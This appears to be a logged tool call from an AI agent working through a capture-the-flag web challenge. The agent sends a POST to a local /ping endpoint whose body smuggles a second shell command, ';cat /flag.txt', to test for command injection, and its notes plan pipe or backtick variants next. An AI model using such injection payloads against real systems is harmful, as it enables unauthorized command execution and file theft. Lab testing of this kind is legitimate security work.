# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 在正则捕获组内用分号拼接命令测试二次shell解析

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with flag if capture group is shell-evaluated; fallback to pipe or backtick in capture group","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"ip_address=127.0.0.1\n1;cat /flag.txt packets transmitted, 2 received, 0% packet loss","content-type":"application/x-www-form-urlencoded","method":"POST","redirect-times":3,"regexp-match":"flag\\{|uid=|root|error|exception|traceback|parse|template|parser|output|cat|open|read","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32805/ping"},"human_readable_thought":"在正则捕获组内用分号拼接命令测试二次shell解析","identifier":"test_semicolon_in_capture_group","next_movements":[{"id":"try_regex_capture_group_injection","op":"doing"}]}
```

